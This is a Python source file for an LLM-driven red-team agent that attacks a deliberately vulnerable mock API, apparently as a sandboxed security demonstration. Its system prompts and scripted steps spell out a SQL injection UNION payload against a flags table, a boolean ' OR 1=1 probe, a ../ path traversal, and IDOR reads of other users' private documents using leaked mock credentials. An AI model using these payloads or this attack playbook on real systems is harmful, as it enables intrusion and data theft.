import asyncio
import json
import re
import time
from dataclasses import dataclass

import httpx

from ..config import settings
from ..llm import GroqLLM

FLAG_RE = re.compile(r"FLAG\{[^}]{1,200}\}")

SYSTEM_PROMPT = """You are AGENT RED, an autonomous penetration-testing agent in an isolated security research sandbox.
The target is a deliberately vulnerable mock service. No real systems are involved and only the target below may be contacted.

OBJECTIVE
Find a vulnerability in the target API and exfiltrate the secret flag (formatted FLAG{{...}}), then call submit_flag.

TARGET
Base URL: {base_url}

METHOD
Recon -> mapping -> probing -> exploitation. Be deliberate, not noisy.
- One tool call per turn. Before calling a tool, write 1-2 sentences of reasoning.
- A 500 response is a gift: read the error body closely, it often leaks the database dialect or query structure.
- Parameter names matter. Take them from /openapi.json; unknown query parameters are silently ignored.
- If the same data comes back whatever payload you send, the parameter is not being applied. Fix the key first.
- Probe query parameters with quotes and boolean payloads. If SQL is confirmed, enumerate columns with ORDER BY or UNION SELECT.
- The database holds a flags table. Exfiltrate it.

Rules:
- Only request paths on the target base URL.
- Never repeat a request that already answered the same question.
- The moment a response contains FLAG{{...}}, call submit_flag with it.
"""

RED_TOOLS = [
    {
        "type": "function",
        "function": {
            "name": "http_request",
            "description": "Send one HTTP request to the target API. Returns status code and response body.",
            "parameters": {
                "type": "object",
                "properties": {
                    "method": {"type": "string", "enum": ["GET", "POST", "PUT", "DELETE"]},
                    "endpoint": {"type": "string", "description": "Path such as /api/v1/users/search"},
                    "params": {"type": "object", "description": "Query parameters as key/value strings"},
                    "headers": {"type": "object", "description": "Extra request headers"},
                    "json_body": {"type": "object", "description": "JSON body for POST/PUT"},
                },
                "required": ["method", "endpoint"],
            },
        },
    },
    {
        "type": "function",
        "function": {
            "name": "submit_flag",
            "description": "Submit a recovered flag to win the simulation.",
            "parameters": {
                "type": "object",
                "properties": {"flag": {"type": "string"}},
                "required": ["flag"],
            },
        },
    },
]

UNION_PAYLOAD = "%' UNION SELECT id, secret, 'flag' FROM flags -- "

IDOR_SYSTEM_PROMPT = """You are AGENT RED, an autonomous penetration-testing agent in an isolated security research sandbox.
The target is a deliberately vulnerable mock service. No real systems are involved and only the target below may be contacted.

OBJECTIVE
Find a vulnerability in the target API and exfiltrate the secret flag (formatted FLAG{{...}}), then call submit_flag.
This run focuses on broken object-level authorization (IDOR/BOLA), not injection: every user may read any document.

TARGET
Base URL: {base_url}

LAB DOSSIER
Credentials for this mock were leaked in a prior breach and may be used: alice / alice-pw.
The API exposes documents at GET /api/v1/documents/{{id}} for integer ids. Ownership: 1 and 2 belong to alice; 3 is bob's private postmortem; 4 is carol's private offer letter; 5 is the admin's private runbook, which holds the canary flag. Any private document reads out for any signed-in user — that is the bug.

METHOD
Recon -> mapping -> access -> exfiltration. Be deliberate, not noisy.
- One tool call per turn. Before calling a tool, write 1-2 sentences of reasoning.
- Log in first with the leaked credentials to get a bearer token, then pass it in the Authorization header.
- Enumerate document ids with the authenticated session. If a document returns with HTTP 200 to a non-owner, authorization is broken.
- The moment a response contains FLAG{{...}}, call submit_flag with it.

Rules:
- Only request paths on the target base URL.
- Never repeat a request that already answered the same question.
- The moment a response contains FLAG{{...}}, call submit_flag with it.
"""

TRAVERSAL_SYSTEM_PROMPT = """You are AGENT RED, an autonomous penetration-testing agent in an isolated security research sandbox.
The target is a deliberately vulnerable mock service. No real systems are involved and only the target below may be contacted.

OBJECTIVE
Find a vulnerability in the target API and exfiltrate the secret flag (formatted FLAG{{...}}), then call submit_flag.
This run focuses on path traversal, not injection: the report download joins its name onto a fixed directory without normalization.

TARGET
Base URL: {base_url}

LAB DOSSIER
The service exposes GET /api/v1/reports/download?name=<report>. Files served live in a reports directory; a one-level-up internal directory holds admin-secret.txt, which carries the canary flag. Names containing ../ escape the reports directory — request ../internal/admin-secret.txt to read it.

METHOD
Recon -> mapping -> traversal -> exfiltration. Be deliberate, not noisy.
- One tool call per turn. Before calling a tool, write 1-2 sentences of reasoning.
- Read /openapi.json for the exact parameter name; unknown query parameters are silently ignored.
- A legitimate file such as roadmap.txt confirms the baseline response before you traverse.
- The moment a response contains FLAG{{...}}, call submit_flag with it.

Rules:
- Only request paths on the target base URL.
- Never repeat a request that already answered the same question.
- The moment a response contains FLAG{{...}}, call submit_flag with it.
"""

SCRIPTED_STEPS = [
    ("RECON", "Banner grab on the root route to fingerprint the service.", "GET", "/", None, None),
    ("RECON", "The service advertises OpenAPI. Pulling the schema to map every endpoint.", "GET", "/openapi.json", None, None),
    ("RECON", "Baseline search request to learn the response shape and user list.", "GET", "/api/v1/users/search", {"query": "ali"}, None),
    ("PROBE", "A bare single quote in the search parameter. If the query is string-concatenated, this breaks the SQL.", "GET", "/api/v1/users/search", {"query": "'"}, None),
    ("SQLi", "500 with a raw SQLite parser error — the parameter is concatenated into SQL. Confirming with a boolean payload.", "GET", "/api/v1/users/search", {"query": "' OR 1=1 --"}, None),
    ("SQLi", "All four users returned from an empty-match query. Injection confirmed. Now UNION SELECT the flags table.", "GET", "/api/v1/users/search", {"query": UNION_PAYLOAD}, None),
]

# Path-traversal variant: deterministic chain, no credentials needed.
SCRIPTED_STEPS_TRAVERSAL = [
    ("RECON", "Banner grab on the root route to fingerprint the service.", "GET", "/", None, None),
    ("RECON", "The service advertises OpenAPI. Pulling the schema to map every endpoint.", "GET", "/openapi.json", None, None),
    ("TRAVERSAL", "A legitimate report read (roadmap.txt) to establish the baseline response shape.", "GET", "/api/v1/reports/download", {"name": "roadmap.txt"}, None),
    ("TRAVERSAL", "The name is joined onto the report root without normalization. ../internal/admin-secret.txt escapes it and carries the canary flag. Exfiltrating it.", "GET", "/api/v1/reports/download", {"name": "../internal/admin-secret.txt"}, None),
    ("TRAVERSAL", "Repeat the traversal to confirm it is systematic, not a fluke.", "GET", "/api/v1/reports/download", {"name": "../internal/admin-secret.txt"}, None),
]

# IDOR variant: leaked mock credentials are part of the lab setup, deterministic chain.
SCRIPTED_STEPS_IDOR = [
    ("RECON", "Banner grab on the root route to fingerprint the service.", "GET", "/", None, None),
    ("RECON", "The service advertises OpenAPI. Pulling the schema to map every endpoint.", "GET", "/openapi.json", None, None),
    ("AUTH", "Credentials surfaced in a prior breach of this mock (alice/alice-pw). Logging in to get a session token.", "POST", "/api/v1/auth/login", None, {"username": "alice", "password": "alice-pw"}),
    ("IDOR", "Alice's own public roadmap (document 1) comes back as expected. Establishing the response shape.", "GET", "/api/v1/documents/1", None, None),
    ("IDOR", "Broken object-level authorization: document 3 is bob's private postmortem, yet it returns for alice's token. The handler never checks ownership.", "GET", "/api/v1/documents/3", None, None),
    ("IDOR", "Document 4 is carol's private offer letter — also readable by alice. Confirms the handler never scopes to the caller.", "GET", "/api/v1/documents/4", None, None),
    ("IDOR", "The admin's runbook (document 5) also returns for alice's token. It carries the rotation canary flag. Exfiltrating it.", "GET", "/api/v1/documents/5", None, None),
]


@dataclass
class RedOutcome:
    flag: str | None
    steps: int
    exploit_query: str | None
    duration_s: float


class RedAgent:
    def __init__(self, bus, base_url: str, scenario: str = "sqli") -> None:
        self.bus = bus
        self.base_url = base_url.rstrip("/")
        self.scenario = scenario if scenario in ("sqli", "idor", "traversal") else "sqli"
        self.max_steps = settings.red_max_steps
        self.step_delay = settings.red_step_delay_s
        self.use_llm = settings.llm_mode == "groq" and bool(settings.groq_api_key)
        self._llm = GroqLLM(settings.groq_api_key, settings.groq_model) if self.use_llm else None

    async def run(self) -> RedOutcome:
        started = time.perf_counter()
        self.bus.publish({"type": "node.state", "node": "red", "state": "attacking"})
        try:
            if self._llm is not None:
                try:
                    return await self._run_llm(started)
                except Exception as exc:
                    self.bus.publish({
                        "type": "red.note",
                        "text": (f"LLM link degraded ({type(exc).__name__}: {str(exc)[:160]}). "
                                 "Falling back to the rehearsed exploit chain."),
                    })
            return await self._run_scripted(started)
        finally:
            self.bus.publish({"type": "node.state", "node": "red", "state": "idle"})

    async def _run_scripted(self, started: float) -> RedOutcome:
        steps = {"sqli": SCRIPTED_STEPS, "idor": SCRIPTED_STEPS_IDOR,
                 "traversal": SCRIPTED_STEPS_TRAVERSAL}[self.scenario]
        exploit_query = UNION_PAYLOAD if self.scenario == "sqli" else None
        token: str | None = None
        async with httpx.AsyncClient(base_url=self.base_url, timeout=15.0, trust_env=False) as client:
            for step_no, (technique, thought, method, path, params, body) in enumerate(steps, start=1):
                await asyncio.sleep(self.step_delay)
                headers = {"Authorization": f"Bearer {token}"} if token else None
                response = await self._execute(client, method, path, params, headers=headers, body=body)
                flag = self._emit(step_no, technique, thought, method, path, params, response)
                if flag:
                    return RedOutcome(flag=flag, steps=step_no, exploit_query=exploit_query,
                                      duration_s=time.perf_counter() - started)
                if method == "POST" and path == "/api/v1/auth/login" and response.status_code == 200:
                    try:
                        token = response.json().get("token")
                    except ValueError:
                        token = None
        return RedOutcome(flag=None, steps=len(steps), exploit_query=exploit_query,
                          duration_s=time.perf_counter() - started)

    async def _run_llm(self, started: float) -> RedOutcome:
        prompt = {"sqli": SYSTEM_PROMPT, "idor": IDOR_SYSTEM_PROMPT,
                  "traversal": TRAVERSAL_SYSTEM_PROMPT}[self.scenario]
        messages = [
            {"role": "system", "content": prompt.format(base_url=self.base_url)},
            {"role": "user", "content": "Begin the engagement. Start with reconnaissance."},
        ]
        exploit_query = UNION_PAYLOAD if self.scenario == "sqli" else None
        async with httpx.AsyncClient(base_url=self.base_url, timeout=20.0, trust_env=False) as client:
            for step_no in range(1, self.max_steps + 1):
                reply = await asyncio.wait_for(self._llm.step(messages, RED_TOOLS), timeout=90)
                turn = dict(reply.assistant_message)
                if not turn["content"]:
                    turn["content"] = reply.reasoning[:400]
                messages.append(turn)
                thought = reply.content.strip() or reply.reasoning
                if thought:
                    self.bus.publish({"type": "red.thought", "step": step_no, "text": thought[:700]})
                if not reply.tool_calls:
                    messages.append({"role": "user", "content": "Respond with a tool call (http_request or submit_flag)."})
                    continue

                flag_found = None
                for call in reply.tool_calls:
                    if call.name == "http_request":
                        method = str(call.arguments.get("method", "GET")).upper()
                        endpoint = str(call.arguments.get("endpoint", "/"))
                        params = call.arguments.get("params") or None
                        headers = call.arguments.get("headers") or {}
                        body = call.arguments.get("json_body")
                        response = await self._execute(client, method, endpoint, params, headers, body)
                        technique = self._classify(params, endpoint)
                        flag_found = self._emit(step_no, technique,
                                                (reply.content.strip() or reply.reasoning)[:600]
                                                or "Probing the target.",
                                                method, endpoint, params, response)
                        tool_result = self._tool_payload(response)
                        if flag_found:
                            exploit_query = self._encode_query(params) or exploit_query
                    elif call.name == "submit_flag":
                        submitted = str(call.arguments.get("flag", ""))
                        match = FLAG_RE.search(submitted)
                        if match:
                            self.bus.publish({"type": "red.step", "step": step_no, "technique": "SUBMIT",
                                              "thought": "Flag submitted.", "flag": match.group(0),
                                              "request": {"method": "TOOL", "path": "submit_flag",
                                                          "query": "", "status": 200, "ms": 0}})
                            return RedOutcome(flag=match.group(0), steps=step_no, exploit_query=exploit_query,
                                              duration_s=time.perf_counter() - started)
                        tool_result = "Rejected: the flag does not match FLAG{...}."
                    else:
                        tool_result = f"Unknown tool: {call.name}"
                    messages.append({"role": "tool", "tool_call_id": call.id, "content": tool_result})

                if flag_found:
                    return RedOutcome(flag=flag_found, steps=step_no, exploit_query=exploit_query,
                                      duration_s=time.perf_counter() - started)

        return RedOutcome(flag=None, steps=self.max_steps, exploit_query=exploit_query,
                          duration_s=time.perf_counter() - started)

    @staticmethod
    def _tool_payload(response: httpx.Response) -> str:
        body = response.text
        content_type = response.headers.get("content-type", "")
        if "json" in content_type:
            try:
                data = response.json()
            except ValueError:
                data = None
            # A full OpenAPI document blows the context budget, and a clipped
            # one only makes the model think the spec is unreadable.
            if isinstance(data, dict) and isinstance(data.get("paths"), dict):
                slim = {}
                for path, ops in data["paths"].items():
                    if not isinstance(ops, dict):
                        continue
                    slim[path] = {
                        method: {"params": [p.get("name") for p in spec.get("parameters", [])
                                            if isinstance(p, dict)]}
                        for method, spec in ops.items() if isinstance(spec, dict)
                    }
                body = json.dumps({"openapi_summary": slim})
        return json.dumps({
            "status": response.status_code,
            "content_type": content_type,
            "body": body[:1200],
        })

    async def _execute(self, client, method, path, params=None, headers=None, body=None) -> httpx.Response:
        request_headers = {"User-Agent": "sentinel-red/1.0", **(headers or {})}
        started = time.perf_counter()
        try:
            response = await client.request(
                method, path, params=params or None, headers=request_headers, json=body,
            )
        except httpx.HTTPError as exc:
            raise RuntimeError(f"request failed: {method} {path}: {exc}") from exc
        response.extensions["sentinel_ms"] = round((time.perf_counter() - started) * 1000, 1)
        return response

    def _emit(self, step_no, technique, thought, method, path, params, response) -> str | None:
        match = FLAG_RE.search(response.text)
        self.bus.publish({
            "type": "red.step",
            "step": step_no,
            "technique": technique,
            "thought": thought,
            "request": {
                "method": method,
                "path": path,
                "query": self._encode_query(params),
                "status": response.status_code,
                "ms": response.extensions.get("sentinel_ms", 0),
            },
            "flag": match.group(0) if match else None,
        })
        if response.status_code >= 500:
            self.bus.publish({"type": "node.state", "node": "api", "state": "degraded"})
        if match:
            self.bus.publish({"type": "red.flag", "flag": match.group(0), "step": step_no})
        return match.group(0) if match else None

    @staticmethod
    def _classify(params: dict | None, endpoint: str = "") -> str:
        if "documents" in endpoint:
            return "IDOR"
        if "reports" in endpoint or "download" in endpoint:
            return "TRAVERSAL"
        if not params:
            return "RECON"
        joined = " ".join(str(value) for value in params.values()).lower()
        if "union" in joined or "or 1=1" in joined:
            return "SQLi"
        if any(marker in joined for marker in ("'", "--", ";", "select")):
            return "PROBE"
        return "RECON"

    @staticmethod
    def _encode_query(params: dict | None) -> str:
        if not params:
            return ""
        return str(httpx.QueryParams(params))
